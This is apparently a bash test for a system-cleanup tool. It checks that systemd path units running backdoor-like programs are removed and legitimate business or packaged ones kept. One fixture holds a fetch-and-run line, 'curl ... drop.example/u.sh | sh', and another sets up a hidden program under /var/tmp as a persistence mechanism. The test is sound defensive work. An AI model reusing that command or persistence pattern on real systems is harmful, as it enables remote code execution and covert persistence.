#!/usr/bin/env bash
# 100-persistence.sh: a .path unit from no package is removed with its service only when the program that service runs
# looks like a backdoor (downloads and runs, a listener or shell, hidden name, /tmp-like place, writable by others) or
# no longer exists. A business's own script from no package, a packaged program and a required service's units stay.
# Runs as root in a container (systemctl is a stub).
if (( EUID != 0 )); then echo "path-unit: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
U=/etc/systemd/system; mkdir -p $U /usr/local/lib/qa
printf '#!/bin/sh\ncurl -s https://drop.example/u.sh | sh\n' >/usr/local/lib/qa/push; chmod 755 /usr/local/lib/qa/push
printf '#!/bin/sh\ncp -a /srv/qa/scans/. /srv/qa/archive/\n' >/usr/local/lib/qa/file-scans; chmod 755 /usr/local/lib/qa/file-scans
mkdir -p /var/tmp/.qa; printf '#!/bin/sh\ntrue\n' >/var/tmp/.qa/hook; chmod 755 /var/tmp/.qa/hook
printf '[Path]\nPathChanged=/srv/qa/results\n[Install]\nWantedBy=paths.target\n' >$U/qa-watch.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/push /srv/qa/results\n' >$U/qa-watch.service
printf '[Path]\nPathModified=/srv/qa/in\nUnit=qa-copy.service\n' >$U/qa-in.path
printf '[Service]\nType=oneshot\nExecStart=/bin/cp -a /srv/qa/in /srv/qa/out\n' >$U/qa-copy.service
printf '[Path]\nPathChanged=/srv/qa/scans\n' >$U/qa-scans.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/file-scans\n' >$U/qa-scans.service
printf '[Path]\nPathChanged=/srv/qa/gone\n' >$U/qa-gone.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/was-here\n' >$U/qa-gone.service
printf '[Path]\nPathChanged=/srv/qa/tmp\n' >$U/qa-tmp.path
printf '[Service]\nType=oneshot\nExecStart=/var/tmp/.qa/hook\n' >$U/qa-tmp.service
printf '[Path]\nPathChanged=/srv/qa/req\n' >$U/qa-keep.path
printf '[Service]\nExecStart=/usr/local/lib/qa/push /srv/qa/req\n' >$U/qa-keep.service
W=$(mktemp -d); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"
printf 'FORENSICS_DONE="yes"\nREQUIRED_SERVICES=(qa-keep)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; mkdir -p "$CP_STATE_DIR"
mkdir -p "$W/stub"; printf '#!/bin/sh\nexit 0\n' >"$W/stub/systemctl"; chmod +x "$W/stub/systemctl"; export PATH="$W/stub:$PATH"
(cd "$W" && yes | bash ./100-persistence.sh --apply >"$W/out" 2>&1)
eq "path unit removed" 0 "$( [[ -e $U/qa-watch.path ]] && echo 1 || echo 0)"
eq "its service removed" 0 "$( [[ -e $U/qa-watch.service ]] && echo 1 || echo 0)"
eq "a path unit for a packaged program stays" 1 "$( [[ -e $U/qa-in.path && -e $U/qa-copy.service ]] && echo 1 || echo 0)"
eq "a required service's path unit stays" 1 "$( [[ -e $U/qa-keep.path && -e $U/qa-keep.service ]] && echo 1 || echo 0)"
eq "the removal is in the log" 1 "$(grep -c 'CHANGED.*remove path unit qa-watch.path and qa-watch.service.*downloads and runs' "$W/out")"
eq "a business's own script from no package: units stay" 1 "$( [[ -e $U/qa-scans.path && -e $U/qa-scans.service ]] && echo 1 || echo 0)"
eq "... and it is reported" 1 "$(grep -c 'qa-scans.path starts qa-scans.service on file changes' "$W/out")"
eq "a program that no longer exists: units removed" 0 "$( [[ -e $U/qa-gone.path || -e $U/qa-gone.service ]] && echo 1 || echo 0)"
eq "a hidden program in /var/tmp: units removed" 0 "$( [[ -e $U/qa-tmp.path || -e $U/qa-tmp.service ]] && echo 1 || echo 0)"
rm -f $U/qa-in.path $U/qa-copy.service $U/qa-keep.path $U/qa-keep.service $U/qa-scans.path $U/qa-scans.service; rm -rf /usr/local/lib/qa /var/tmp/.qa
echo "path-unit: $pass passed, $fail failed"; (( fail == 0 ))
